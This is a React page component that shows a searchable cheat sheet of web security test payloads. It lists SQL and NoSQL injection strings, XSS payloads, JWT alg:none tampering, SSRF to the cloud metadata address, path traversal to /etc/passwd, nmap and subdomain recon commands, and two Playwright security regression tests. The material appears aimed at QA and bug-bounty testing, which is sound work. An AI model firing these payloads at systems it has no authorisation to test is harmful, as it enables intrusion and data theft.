'use client';

import { useMemo, useState } from 'react';
import { Search } from 'lucide-react';
import { CopyButton } from '@/components/CopyButton';

type SheetCategory =
  | 'All'
  | 'SQLi'
  | 'XSS'
  | 'Auth & IDOR'
  | 'SSRF & SSTI'
  | 'Recon & Nmap (CEH)'
  | 'Playwright Security QA';

interface CheatItem {
  title: string;
  category: Exclude<SheetCategory, 'All'>;
  code: string;
  note: string;
}

const CHEAT_ITEMS: CheatItem[] = [
  {
    title: 'Classic SQLi Boolean Auth Bypass',
    category: 'SQLi',
    code: `' OR '1'='1'--`,
    note: 'Tests unparameterized string concatenation in login/filter fields.',
  },
  {
    title: 'SQLi Time-Based Blind Probe (Postgres / MySQL)',
    category: 'SQLi',
    code: `'; SELECT pg_sleep(5)--\n' OR SLEEP(5)--`,
    note: 'If the HTTP response takes ~5 seconds longer, blind SQLi is likely present.',
  },
  {
    title: 'NoSQL Injection JSON Operator Probe',
    category: 'SQLi',
    code: `{"email": {"$ne": null}, "password": {"$ne": null}}`,
    note: 'Tests MongoDB/NoSQL login APIs that fail to validate string types.',
  },
  {
    title: 'Reflected / Stored XSS Event Handler (Works in innerHTML)',
    category: 'XSS',
    code: `<img src=x onerror=alert(document.domain)>`,
    note: 'Safe proof-of-concept showing JS execution in the target origin.',
  },
  {
    title: 'Attribute Breakout XSS',
    category: 'XSS',
    code: `"><svg onload=alert(1)>`,
    note: 'Escapes HTML attributes like <input value="...">. ',
  },
  {
    title: 'JavaScript URI Link Probe',
    category: 'XSS',
    code: `javascript:alert(document.domain)`,
    note: 'Test in profile website, redirect, or button href fields.',
  },
  {
    title: 'JWT alg:none Header Tamper',
    category: 'Auth & IDOR',
    code: `{"alg":"none","typ":"JWT"}`,
    note: 'Base64url-encode as header and strip signature to test weak JWT verification.',
  },
  {
    title: 'Mass Assignment JSON Extension',
    category: 'Auth & IDOR',
    code: `{"name": "QA User", "role": "admin", "isAdmin": true, "isVerified": true}`,
    note: 'Append privileged fields to PATCH /api/me or POST /api/register.',
  },
  {
    title: 'Parallel Race Condition Console Snippet',
    category: 'Auth & IDOR',
    code: `Promise.all(Array.from({length: 10}, () => fetch('/api/redeem', {method:'POST', credentials:'include'})))`,
    note: 'Tests single-use coupons, gift cards, or wallet transfers against concurrent requests.',
  },
  {
    title: 'SSTI Math Evaluation Probes',
    category: 'SSRF & SSTI',
    code: `{{7*7}}  \${7*7}  <%= 7*7 %>`,
    note: 'If rendered output prints "49", server-side template injection is confirmed.',
  },
  {
    title: 'AWS / Cloud Metadata SSRF Probe',
    category: 'SSRF & SSTI',
    code: `http://169.254.169.254/latest/meta-data/`,
    note: 'Test in webhooks, PDF generators, and "Import from URL" features.',
  },
  {
    title: 'Path Traversal File Read Probe',
    category: 'SSRF & SSTI',
    code: `../../../../etc/passwd`,
    note: 'Test in ?file=, ?download=, or ?template= query parameters.',
  },
  {
    title: 'CEH Nmap SYN + Service Version + Default Scripts',
    category: 'Recon & Nmap (CEH)',
    code: `nmap -sS -sV -sC -oN scan.txt target.com`,
    note: 'Classic CEH scanning command to enumerate open ports and service banners.',
  },
  {
    title: 'Subdomain Enumeration + Live Host Check',
    category: 'Recon & Nmap (CEH)',
    code: `subfinder -d target.com -silent | httpx -status-code -title`,
    note: 'Passive Bug Bounty recon one-liner to find live staging/dev subdomains.',
  },
  {
    title: 'Google Dork: Exposed Configs & Backups',
    category: 'Recon & Nmap (CEH)',
    code: `site:target.com (ext:env OR ext:sql OR ext:log OR ext:bak)`,
    note: 'Passive OSINT check for accidentally indexed sensitive files.',
  },
  {
    title: 'Playwright: Assert Security Headers & HttpOnly Cookie',
    category: 'Playwright Security QA',
    code: `test('security headers & cookie flags are enforced', async ({ request, context }) => {
  const res = await request.get('https://staging.yourapp.com/');
  expect(res.headers()['x-content-type-options']).toBe('nosniff');
  expect(res.headers()['x-frame-options']).toMatch(/DENY|SAMEORIGIN/i);
  const cookies = await context.cookies();
  const session = cookies.find(c => c.name === 'session');
  if (session) {
    expect(session.httpOnly).toBe(true);
    expect(session.secure).toBe(true);
  }
});`,
    note: 'Drop into your Playwright regression suite to catch header/cookie regressions in CI.',
  },
  {
    title: 'Playwright: Automated IDOR Regression Check',
    category: 'Playwright Security QA',
    code: `test('User B cannot read User A invoice (IDOR)', async ({ request }) => {
  const res = await request.get('https://staging.yourapp.com/api/v1/invoices/1041', {
    headers: { Authorization: \`Bearer \${process.env.USER_B_TOKEN}\` },
  });
  expect([403, 404]).toContain(res.status());
});`,
    note: 'Automated QA check that prevents IDOR regressions on every pull request.',
  },
];

const CATEGORIES: SheetCategory[] = [
  'All',
  'SQLi',
  'XSS',
  'Auth & IDOR',
  'SSRF & SSTI',
  'Recon & Nmap (CEH)',
  'Playwright Security QA',
];

export default function CheatSheetsPage() {
  const [category, setCategory] = useState<SheetCategory>('All');
  const [query, setQuery] = useState('');

  const filtered = useMemo(() => {
    return CHEAT_ITEMS.filter((item) => {
      const catOk = category === 'All' || item.category === category;
      const q = query.trim().toLowerCase();
      const qOk =
        !q ||
        item.title.toLowerCase().includes(q) ||
        item.code.toLowerCase().includes(q) ||
        item.note.toLowerCase().includes(q);
      return catOk && qOk;
    });
  }, [category, query]);

  return (
    <div className="mx-auto max-w-6xl px-4 py-12 sm:px-6 space-y-8">
      <header className="flex flex-wrap items-end justify-between gap-4 border-b border-neutral-200 pb-6">
        <div>
          <p className="font-mono text-[11px] uppercase tracking-[0.2em] text-neutral-500">
            Reference Vault
          </p>
          <h1 className="mt-2 text-3xl font-semibold tracking-[-0.03em] text-neutral-950">
            Payloads, Commands &amp; Playwright Specs
          </h1>
          <p className="mt-2 text-sm text-neutral-600">
            Copyable QA-safe probes, CEH Nmap flags, and Playwright security assertions.
          </p>
        </div>

        <div className="relative w-full sm:w-64">
          <Search className="pointer-events-none absolute left-0 top-1/2 h-4 w-4 -translate-y-1/2 text-neutral-400" />
          <input
            type="text"
            value={query}
            onChange={(e) => setQuery(e.target.value)}
            placeholder="Search nmap, xss, playwright..."
            className="w-full border-b border-neutral-300 bg-transparent py-1.5 pl-6 pr-2 text-sm text-neutral-950 placeholder:text-neutral-400 focus:border-neutral-950 focus:outline-none"
          />
        </div>
      </header>

      <div className="flex flex-nowrap overflow-x-auto no-scrollbar sm:flex-wrap gap-x-5 gap-y-2 border-b border-neutral-200 pb-3 -mx-4 px-4 sm:mx-0 sm:px-0">
        {CATEGORIES.map((c) => (
          <button
            key={c}
            type="button"
            onClick={() => setCategory(c)}
            className={`shrink-0 whitespace-nowrap text-xs transition-colors cursor-pointer ${
              category === c
                ? 'font-semibold text-neutral-950 underline decoration-orange-600 decoration-2 underline-offset-[13px]'
                : 'text-neutral-500 hover:text-neutral-950'
            }`}
          >
            {c}
          </button>
        ))}
      </div>

      <div className="grid grid-cols-1 gap-5 md:grid-cols-2">
        {filtered.map((item, idx) => (
          <div
            key={idx}
            className="rounded-lg border border-neutral-200 bg-white p-5 flex flex-col justify-between gap-3"
          >
            <div className="flex items-start justify-between gap-2">
              <div>
                <span className="font-mono text-[10px] uppercase tracking-wider text-orange-600">
                  {item.category}
                </span>
                <h3 className="mt-0.5 text-sm font-semibold text-neutral-950">{item.title}</h3>
              </div>
              <CopyButton text={item.code} />
            </div>

            <pre className="overflow-x-auto rounded-md bg-[#141416] p-3.5 font-mono text-xs text-neutral-100 leading-relaxed">
              {item.code}
            </pre>

            <p className="text-xs text-neutral-500">{item.note}</p>
          </div>
        ))}
      </div>
    </div>
  );
}
